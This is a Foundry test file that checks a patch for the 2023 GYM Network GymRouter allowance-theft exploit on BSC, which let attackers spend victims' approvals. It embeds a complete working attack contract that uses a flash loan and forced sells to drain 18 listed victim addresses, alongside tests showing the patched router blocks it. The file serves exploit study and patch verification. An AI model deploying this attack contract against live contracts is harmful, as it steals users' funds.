// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the GYM Network GymRouter allowance theft (BSC, July 2023).
//
// The fix (patch/fix.diff) is the change GYM Network shipped in its later GymRouter
// implementation (0xc3a755…): every `safeTransferFrom(to, address(this), …)` becomes
// `safeTransferFrom(msg.sender, address(this), …)`, so the router only spends the
// caller's own allowance. The patched runtime in patch/runtime/<address>.hex is the
// patched source compiled with the on-chain implementation's exact settings; it is built
// by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode. The GymRouter proxy delegatecalls into that
// implementation address.
//
// Run: _shared/run_poc.sh 2023-07-GYMNET_exp --match-path test/GYMNET_patch.sol -vv

interface IGymRouterPatch {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] memory path,
        address to
    ) external;
}

IERC20 constant GYMNET = IERC20(0x0012365F0a1E5F30a5046c680DCB21D07b15FcF7);
IERC20 constant FAKE_USDT = IERC20(0x2A1ee1278a8b64fd621B46e3ee9c08071cA3A8a5);
IERC20 constant CAKE_LP = IERC20(0x8e1b75e6c43aEAf5055De07Ab4b76E356d7BB2db); // GYMNET/fakeUSDT
Uni_Pair_V2 constant FLASH_PAIR = Uni_Pair_V2(0xf5D3cba24783586Db9e7F35188EC0747FfB55F9B);
Uni_Router_V2 constant PANCAKE_ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IGymRouterPatch constant GYM_ROUTER = IGymRouterPatch(0x6b869795937DD2B6F4E03d5A0Ffd07A8AD8c095B); // proxy

/// The DeFiHackLabs attack from test/GYMNET_exp.sol (testExploit, pancakeCall,
/// GYMNETTofakeUSDT), moved into its own contract so it can run against both versions.
contract GymAttacker {
    function victims() public pure returns (address[] memory v) {
        v = new address[](18);
        v[0] = 0x0C8bbd0629050b78C91F1AAfDCF04e90238B3568;
        v[1] = 0xbDFcA747646975F3bb9dA26BD55DAf2168c40Fe7;
        v[2] = 0x4AD478039bE7D1aD17C2eCBEb1029c29366c2789;
        v[3] = 0x081c96340738e397111E010137E04E97fB444E74;
        v[4] = 0xb611329241a51F84519BDc773E5E98F94e2D7491;
        v[5] = 0x3720d2BbFC8Bd5d6D62c8bf71fFD33Ea20cbEAE5;
        v[6] = 0x07E12a333B500a2f7048131400f0D216eb226F10;
        v[7] = 0xe01edc2B47576bf4aEF9fa311B1f16961c634F76;
        v[8] = 0x96346D0302E8640fbB165040B3d039bf10ce9565;
        v[9] = 0x88c08aafFDd547EBa783c84c23b549B5222fFB56;
        v[10] = 0x38B9a3Bd8693D59d38769A7CE8802632D1DB9D67;
        v[11] = 0x0E1556F63B7d30D6d7966Cb7b194eA7A8F3C588a;
        v[12] = 0x7E1d08f4960b3825eb3da2abbE3Cc849Ff53576c;
        v[13] = 0xA4265EfFEeeeC7dbc5b323610ccD738E8A1aE298;
        v[14] = 0xE62551B1385FD59C6A39224838Ba432B0F7735f2;
        v[15] = 0xE52234Ed813EBFC625477B4626AB84Ea09A82556;
        v[16] = 0x819B684fd18D0512EFC89c81aEAadFDdA61Fa7fC;
        v[17] = 0xd6c382B2624293cEf5A43E30e12cc0e6b3DEd153;
    }

    function run() external {
        FLASH_PAIR.swap(1_010_000 * 1e18, 0, address(this), new bytes(1));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        GYMNET.approve(address(PANCAKE_ROUTER), ~uint256(0));
        FAKE_USDT.approve(address(PANCAKE_ROUTER), ~uint256(0));
        CAKE_LP.approve(address(PANCAKE_ROUTER), ~uint256(0));

        PANCAKE_ROUTER.addLiquidity(
            address(GYMNET),
            address(FAKE_USDT),
            GYMNET.balanceOf(address(this)),
            FAKE_USDT.balanceOf(address(this)),
            0,
            0,
            address(this),
            block.timestamp + 1000
        );

        address[] memory v = victims();
        for (uint256 i; i < v.length; ++i) {
            _forceSell(v[i]);
        }

        PANCAKE_ROUTER.removeLiquidity(
            address(GYMNET), address(FAKE_USDT), CAKE_LP.balanceOf(address(this)), 0, 0, address(this), block.timestamp + 1000
        );
        GYMNET.transfer(address(FLASH_PAIR), 1_043_936 * 1e18);
    }

    function _forceSell(address victim) internal {
        address[] memory path = new address[](2);
        path[0] = address(GYMNET);
        path[1] = address(FAKE_USDT);
        uint256[] memory amounts = PANCAKE_ROUTER.getAmountsOut(GYMNET.balanceOf(victim), path);
        uint256 amountOutMin = amounts[1] - (amounts[1] / 20);
        GYM_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(GYMNET.balanceOf(victim), amountOutMin, path, victim);
    }
}

contract GYMNETPatchTest is Test {
    address constant GYM_ROUTER_IMPL = 0x177DD7202eb9AE5154fDf3006F8aE93DcB3b45e9; // buggy implementation
    string constant PATCHED_RUNTIME = "patch/runtime/0x177dd7202eb9ae5154fdf3006f8ae93dcb3b45e9.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 30_448_986);
        vm.label(address(GYMNET), "GYMNET");
        vm.label(address(FAKE_USDT), "fakeUSDT");
        vm.label(address(CAKE_LP), "CakeLP");
        vm.label(address(FLASH_PAIR), "PancakePair");
        vm.label(address(PANCAKE_ROUTER), "PancakeRouter");
        vm.label(address(GYM_ROUTER), "GymRouter");
        vm.label(GYM_ROUTER_IMPL, "GymRouterImpl");
    }

    function _applyPatch() internal {
        vm.etch(GYM_ROUTER_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (GymAttacker attacker) {
        attacker = new GymAttacker();
        // the PoC's working capital: deal(fakeUSDT, attacker, 9_990_000e18)
        deal(address(FAKE_USDT), address(attacker), 9_990_000 * 1e18);
    }

    function _victimGymnet(GymAttacker attacker) internal view returns (uint256 total) {
        address[] memory v = attacker.victims();
        for (uint256 i; i < v.length; ++i) {
            total += GYMNET.balanceOf(v[i]);
        }
    }

    /// Control: on the original router the 18 victims' GYMNET is force-sold into the
    /// attacker's pool and the attacker nets ~117,193.51 GYMNET.
    function test_vulnerable_forcedSellsDrainVictims() public {
        GymAttacker attacker = _newAttacker();
        uint256 victimsBefore = _victimGymnet(attacker);
        attacker.run();
        uint256 victimsAfter = _victimGymnet(attacker);
        emit log_named_decimal_uint("vulnerable: victims' GYMNET before", victimsBefore, 18);
        emit log_named_decimal_uint("vulnerable: victims' GYMNET after", victimsAfter, 18);
        emit log_named_decimal_uint("vulnerable: attacker GYMNET profit", GYMNET.balanceOf(address(attacker)), 18);
        assertEq(victimsAfter, 0, "every victim's GYMNET is force-sold");
        assertGt(GYMNET.balanceOf(address(attacker)), 117_000 * 1e18, "attacker nets ~117k GYMNET");
    }

    /// Patched: the same attack reverts on the first forced sell, because the router now
    /// pulls from the attack contract (no allowance) instead of the victim.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        GymAttacker attacker = _newAttacker();
        address[] memory v = attacker.victims();
        uint256 victimsBefore = _victimGymnet(attacker);
        uint256 allowance0 = GYMNET.allowance(v[0], address(GYM_ROUTER));
        uint256 pairBefore = GYMNET.balanceOf(address(FLASH_PAIR));

        vm.expectRevert("GymNet::transferFrom: transfer amount exceeds spender allowance");
        attacker.run();

        emit log_named_decimal_uint("patched: victims' GYMNET before", victimsBefore, 18);
        emit log_named_decimal_uint("patched: victims' GYMNET after", _victimGymnet(attacker), 18);
        emit log_named_decimal_uint("patched: attacker GYMNET", GYMNET.balanceOf(address(attacker)), 18);
        assertEq(_victimGymnet(attacker), victimsBefore, "victims keep all their GYMNET");
        assertEq(GYMNET.allowance(v[0], address(GYM_ROUTER)), allowance0, "victim allowance untouched");
        assertEq(GYMNET.balanceOf(address(FLASH_PAIR)), pairBefore, "flash-loan pair untouched");
        assertEq(GYMNET.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// The patch keeps the router working: a user who approved it swaps their own GYMNET,
    /// the output goes to the recipient they choose, and the recipient's tokens are not used.
    function test_patched_callerSwapsOwnTokensToRecipient() public {
        _applyPatch();
        address holder = 0xbDFcA747646975F3bb9dA26BD55DAf2168c40Fe7; // a GYMNET holder with a router allowance
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 amountIn = 1e16; // 0.01 GYMNET (the GYMNET/fakeUSDT pool is tiny at this block)

        vm.prank(holder);
        GYMNET.transfer(alice, amountIn);
        assertEq(GYMNET.balanceOf(alice), amountIn, "alice funded");

        vm.prank(alice);
        GYMNET.approve(address(GYM_ROUTER), amountIn);

        address[] memory path = new address[](2);
        path[0] = address(GYMNET);
        path[1] = address(FAKE_USDT);
        // GymRouter requires amountOutMin >= 90% of amountIn at the pool's 1-GYMNET quote
        uint256 minOut = (amountIn * PANCAKE_ROUTER.getAmountsOut(1e18, path)[1] * 90) / 1e20 + 1;
        uint256 holderBefore = GYMNET.balanceOf(holder);

        vm.prank(alice);
        GYM_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amountIn, minOut, path, bob);

        emit log_named_decimal_uint("patched: bob received fakeUSDT", FAKE_USDT.balanceOf(bob), 18);
        assertEq(GYMNET.balanceOf(alice), 0, "the caller's GYMNET is spent");
        assertGe(FAKE_USDT.balanceOf(bob), minOut, "the recipient receives the output");
        assertEq(GYMNET.allowance(alice, address(GYM_ROUTER)), 0, "the caller's allowance is used");
        assertEq(GYMNET.balanceOf(holder), holderBefore, "third-party GYMNET untouched");

        // And a third party can no longer spend the holder's standing allowance.
        vm.prank(alice);
        vm.expectRevert("GymNet::transferFrom: transfer amount exceeds spender allowance");
        GYM_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amountIn, minOut, path, holder);
    }
}
